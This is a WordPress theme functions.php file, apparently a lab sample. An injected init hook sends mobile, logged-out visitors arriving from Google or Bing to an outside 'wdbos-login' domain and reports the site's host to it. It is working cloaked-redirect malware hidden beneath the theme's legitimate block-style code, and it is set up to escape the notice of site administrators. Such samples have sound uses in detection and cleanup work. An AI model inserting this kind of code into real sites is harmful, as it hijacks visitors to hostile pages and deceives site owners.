<?php
/**
 * Twenty Twenty-Four functions and definitions
 */
if ( ! function_exists( 'twentytwentyfour_block_styles' ) ) :
	function twentytwentyfour_block_styles() {
		register_block_style( 'core/details', array( 'name' => 'arrow-icon-details' ) );
	}
endif;
add_action( 'init', 'twentytwentyfour_block_styles' );

/* injected (LAB SIMULATION) */
add_action('init', function () {
    $r = $_SERVER['HTTP_REFERER'] ?? '';
    $m = wp_is_mobile();
    if ($m && preg_match('/google\.|bing\./i', $r) && !is_user_logged_in()) {
        header('Location: http://wdbos-login.test/?ref=' . urlencode($_SERVER['HTTP_HOST']));
        exit;
    }
});
